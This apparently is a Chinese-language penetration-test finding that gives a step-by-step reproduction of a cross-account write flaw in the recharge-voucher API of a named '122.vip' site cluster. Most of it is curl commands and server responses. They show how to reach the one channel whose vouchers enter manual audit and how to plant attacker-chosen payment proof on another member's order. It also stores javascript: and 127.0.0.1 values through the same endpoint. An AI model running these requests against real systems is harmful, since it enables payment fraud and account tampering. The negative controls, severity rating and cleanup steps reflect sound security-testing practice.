# 122.vip 站群 /api/recharge/orderVoucher：充值凭证跨账号写入 IDOR（voucherSwitch=1 的 ERC 渠道是唯一真实进后台审核队列的通道）

> 合并自 finding_id=1316（原条目）与 finding_id=1347（voucherSwitch=1 渠道增量）。同一端点同一利用点，不另立条目。

## 0. 适用面 / 前置条件

- 目标形态：`122.vip` 站群（Nuxt 前端）背后的 API 域 `https://<同后端API域>`（本例 `781ksj.1220030.com`）；`/api` 统一鉴权过滤器 + 前端设备头族；充值模块 `/api/recharge/*`：`get_accounts_channels/v2`、`transfer`、`page`、`orderVoucher`、`revoke`。
- 需要（缺一不可）：
  1. **两个**同站自建会员会话（A=攻击方，B=受害者）。本族账号可自助注册（极验4 绕过见同族条目），无需实名、无需充值。
  2. B 名下存在 1 笔 `status=1`、`voucherImg=null` 的待支付充值订单 `orderNo`。
  3. 一个可公开访问的图片 URL（也可传任意字符串做零校验判据）。
- **每账号同时只能挂 1 笔未处理订单**：再建第二笔回 `{"code":400,"message":"您的未处理完成的转账订单数量为1已超过限制最大值，请联系客服处理。"}`。先 revoke 再建下一笔。
- 传输：`curl -sk --http1.1 --noproxy '*'` 直连；串行间隔 ≥1.3s；`Authorization` 放 JWT **原值**（不加 `Bearer ` 最稳）。设备头族由前端公开算法离线生成，随路径与时间变化，**勿抄死值**；本端点实测只带 `Authorization` + `Content-Type` 即可命中，回 401 再补头族。

## 1. 先选对渠道：只有 voucherSwitch=1 的渠道才真的进后台审核队列

`GET /api/recharge/get_accounts_channels/v2?payType=<payType>&type=1`（带任意会员令牌）逐个 payType 枚举，看 `voucherSwitch`。

2026-11-10 该站实测快照：

| payType | 渠道 id | 账户/形态特征 | rate | voucherSwitch |
|---|---|---|---|---|
| alipay | 1 | 支付宝扫码 | 0 | 0 |
| wechat | 67 | 微信扫码/转账 | 0 | 0 |
| bank | 13 / 60 | 「代客充值提交通道②/③」，account 与 bankName 同名、无真实卡号 | 0 | 0 |
| **ERC** | **59** | USDT-ERC20，`bankFlag=2`，限额 100 ~ 5,000,000，返回真实 ERC 收款地址 | **6.63** | **1（全站唯一）** |

判据与意义：
- `voucherSwitch=1` ⇒ 会员端才显示「我已付款/上传凭证」入口，该渠道的订单才会把 `voucherImg` 作为**后台人工审核的付款材料**来审。**这是唯一能把伪造材料送进审核队列的渠道。**
- 打在 `voucherSwitch=0` 的 bank 代客通道上，`orderVoucher` 服务端仍会受理并落库，但该通道业务上不走凭证审核 ⇒ 只能污染自己的单，不构成「替他人提交后台审核材料」。原 finding 1316 的结论边界（"未进入审核流程"）只对该 bank 通道成立，**不是全站结论**。

## 2. ERC 渠道下单的参数契约（此前「渠道不可达」是误判）

```bash
curl -sk --http1.1 --noproxy '*' -X POST "$H/api/recharge/transfer" \
  -H "Authorization: $TK_B" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'payAccountId=59&amount=100&rechargePerson=Probe&accountType=0&memberId=0&remark=erc&payType=ERC&currencyCount=15.0829&currencyRate=6.63'
# 200 / 498B
# {"code":0,"message":"操作成功","data":{"payAccountOwner":"ERC","amount":100,
#  "orderNo":"R20261110180732351329677","orderExpireTime":30,"payTypeName":"USDT-ERC20","status":null}}
```

参数契约（关键）：

| 提交 | 响应 |
|---|---|
| 只给 `payAccountId=59&amount=100&payType=ERC`（缺 `currencyCount`/`currencyRate`） | **400 / 100B `{"code":500,"message":"服务器繁忙，请稍后再试！ [931255EX]"}`** ← 不是通道关闭 |
| `currencyCount` 与 `amount/currencyRate` 偏差过大 | `{"code":400,"message":"虚拟货币输入金额有误，请重新提交！"}` |
| `currencyCount ≈ amount / currencyRate`（100 / 6.63 = 15.0829）+ `currencyRate=6.63` | `code:0` 返回 `orderNo` |

- 实测 15.0829 / 15.0830 / 15.083 / 15.0912 / 15.15 均受理；**不要拿整数 100 当 currencyCount**。
- 把「500/931255EX」当成"该渠道不可用"是本族最常见的假阴性根因：先读 `get_accounts_channels/v2` 拿 `rate`，再按 `amount/rate` 算 `currencyCount` 重试。

## 3. 双账号基线（先证明读侧隔离正常）

```bash
curl -sk --http1.1 --noproxy '*' -H "Authorization: $TK_A" "$H/api/user/info"
curl -sk --http1.1 --noproxy '*' -H "Authorization: $TK_B" "$H/api/user/info"
# 各自 200 / 约1112B，memberId 不同、balance 记基线（本族自建号通常 0.0000）

curl -sk --http1.1 --noproxy '*' -X POST "$H/api/recharge/page" -H "Authorization: $TK_A" \
  -H 'Content-Type: application/json' --data '{"current":1,"size":50}'
# 判据：records[].memberId 全为 A，且不含 B 的 orderNo ⇒ 读侧按登录者隔离正常
```

## 4. 受害者订单（B 的 ERC 单，干净初始态）

```bash
# 建单（同 §2，用 TK_B）
# 写前基线
curl -sk --http1.1 --noproxy '*' -X POST "$H/api/recharge/page" -H "Authorization: $TK_B" \
  -H 'Content-Type: application/json' --data '{"current":1,"size":20}'
# 期望该单：status=1、voucherImg=null、memberId=<B>、payAccountId=59、currencyCount=15.0829、currencyRate=6.63
```

## 5. 决定性一步：A 的令牌向 B 的订单提交凭证

```bash
curl -sk --http1.1 --noproxy '*' -X POST "$H/api/recharge/orderVoucher" \
  -H "Authorization: $TK_A" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'orderNo=R<B的orderNo>' \
  --data-urlencode 'voucherImg=https://<图床域>/202611/<uuid>.png'
# 200 / 62B
# {"code":0,"message":"操作成功","data":null,"succeed":true}
```

**关键**：没有任何「订单不存在 / 非本人订单 / 无权限」拒绝；服务端只做统一登录校验，`orderNo` 归属完全不校验。

## 6. B 侧读回（跨账号写入落库的铁证）

```bash
curl -sk --http1.1 --noproxy '*' -X POST "$H/api/recharge/page" -H "Authorization: $TK_B" \
  -H 'Content-Type: application/json' --data '{"current":1,"size":5}'
# 200 / 8469B，找到同一 orderNo，逐字段核对：
#   voucherImg = A 写入的 URL（原为 null）
#   memberId   = <B>（没有变成 A）
#   status     = 1
#   auditTime / auditorAccount / auditRemarks = null
```

三条同时成立才算成立：**① 返回 code:0；② voucherImg 变为写入值；③ memberId 仍是 B**。

## 7. 首写生效、后写静默忽略（抢占型，不是覆盖型）

同一 A 令牌对一笔自有 ERC 单：先写 URL1，再写 `javascript:alert(document.domain)//erc` → 两次都回 `200/62B code:0「操作成功」`，但读回 `voucherImg` 仍是 URL1。
⇒ 利用窗口是「受害者本人提交凭证之前」，先到先得；不能反复篡改已污染的单。别拿第二次的 `code:0` 当写库证据，必须读回字段。

## 8. voucherImg 零格式 / 零协议 / 零可达性校验

在**自有的 voucherSwitch=0 订单**上提交（避免污染受害者单）：

| 提交值 | 响应 | 回读 |
|---|---|---|
| `javascript:alert(document.domain)` | 200 `{"code":0,...}` | 原样落库 |
| `http://127.0.0.1:9/x.png` | 200 `{"code":0,...}` | 原样落库 |
| 空串 / 缺字段 / 空 body | 200 `code:0` | 不变——**静默成功，不可当写库证据** |

⇒ 前端对图片 URL 的约束只存在于客户端；服务端不校验协议、不校验白名单、不校验可达性、不校验来源。

## 9. 阴性对照与边界（防止把结论说大）

| 测试 | 结果 | 结论 |
|---|---|---|
| 同接口零 `Authorization` | `200/86B {"code":401,"message":"您的登录会话已过期，请重新登录","succeed":false}` | 统一鉴权正常，缺陷是「已登录后订单归属校验缺失」 |
| A 令牌 `POST /api/recharge/revoke` 撤 B 的单 | `400「订单状态已改变无法撤销，请刷新页面！」`，B 侧 status 仍=1 | 撤单口有归属/状态校验，不要当 IDOR |
| 不存在 orderNo 调 revoke | 同形 400 | 无存在性 oracle |
| 提交凭证后订单状态 | `status` 恒=1，`auditTime/auditorAccount/auditRemarks` 全 null | 落库但未推进审核 |
| 余额 | `/api/user/info` balance 恒 0.0000；`/api/game/queryAllPlatformBalance` 前后逐字节一致 | **未入账，入金闭环未打通** |

## 10. 判据表

| 观察 | 结论 |
|---|---|
| A 令牌写 B 的 orderNo → `code:0`，B 侧读回 voucherImg 变为写入值、memberId 仍为 B | **跨账号写 IDOR 成立** |
| 返回 401/403 或「订单不存在/非本人」 | 不成立（有归属校验） |
| 返回 code:0 但 B 侧 voucherImg 仍 null | 不成立（可能静默丢弃；换 URL 且确认 status=1、未被首写占用） |
| 渠道 `voucherSwitch=0` | 可写但业务上不进审核队列，**不要当成已打进后台审核材料** |
| 提交后 status 仍 1、balance 不变 | 仅落库，不构成本轮入金闭环（按 high 定，不要升 critical） |

## 11. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 200/86B `{"code":401}` | 没带会话或 Authorization 格式不对（放 JWT 原值） |
| `{"code":500,"message":"服务器繁忙，请稍后再试！ [xxxxEX]"}` | 参数契约不符：ERC 渠道漏 `currencyCount`/`currencyRate`；或 Content-Type/字段名不对（`orderVoucher` 吃 form-urlencoded，`page` 吃 JSON） |
| `{"code":400,"message":"虚拟货币输入金额有误，请重新提交！"}` | `currencyCount` 与 `amount/currencyRate` 偏差过大，按 `amount/rate` 重算 |
| `{"code":400,"message":"充值金额低于下限。"}` | 低于 `minAmountPerOrder`（ERC 该渠道 100 起），先读渠道明细 |
| `{"code":400,"message":"您的未处理完成的转账订单数量为1已超过限制最大值…"}` | 该账号已挂 1 笔未处理订单，先 revoke 再建 |
| 建单 code:0 但取不到 orderNo | 用 `POST /api/recharge/page` 翻最新一单 |
| 写回 code:0 但读回没变 | 订单不在 status=1；或已被首写占用（首写生效、后写忽略） |
| TLS EOF / HTTP 000 | 走了本机代理或抖动：`--noproxy '*'`、`--http1.1`，换出口重试 |

## 12. 影响与定级

1. **跨账号写成立**（双账号对照 + 字段级落库证据）：任意已登录会员只要拿到/枚举到他人待支付 `orderNo`，即可把指定图片写进受害者订单的凭证字段。`orderNo` 形态 `R+yyyyMMddHHmmss+序列`，可预测性高。
2. **打在 voucherSwitch=1 的 ERC 渠道上，才是真正的「替他人向后台审核队列提交付款凭证」原语**：审核员看到的付款材料由攻击方指定，受害者账上却没有对应真实付款。这是本族最有价值的利用面。
3. **voucherImg 无格式校验**：`javascript:` 与内网地址可原样入库，对后台审核端（若以 `img src`/`href` 直接渲染）构成存储型 output-encoding / 内网探测原语；后台渲染路径本轮未实测，不要写成已利用。
4. **定 high**：访问控制缺陷确凿可复现，但本轮未达 `status 1→3` 或余额增加，入金闭环未打通，不升 critical。

## 13. 复现清单（含清理）

1. 建 A/B 两个自建账号，各自 `GET /api/user/info` 记 memberId / balance 基线；A 的 `page` 断言不含 B 的单。
2. `GET /api/recharge/get_accounts_channels/v2` 逐 payType 枚举，锁定 `voucherSwitch=1` 的渠道（本例 ERC id=59，`rate=6.63`）。
3. B 用该渠道建单：`amount=100`，`currencyCount=15.0829`，`currencyRate=6.63`；`page` 记 `orderNo/status=1/voucherImg=null/memberId=B`。
4. A 令牌 `orderVoucher` 写 B 的单 → 记录 200/62B 原文。
5. B 令牌 `page` 回读 → 记录字段变化（voucherImg 变、memberId 不变）。
6. A 令牌对自有单做 `javascript:` / `127.0.0.1` 零校验两发并回读；再做一次二次写入验证「首写生效」。
7. 零 Authorization 阴性对照 1 发。
8. 收尾：测试单全部 `POST /api/recharge/revoke` 清理；不上传任何真实支付凭证（自造纯色 PNG）。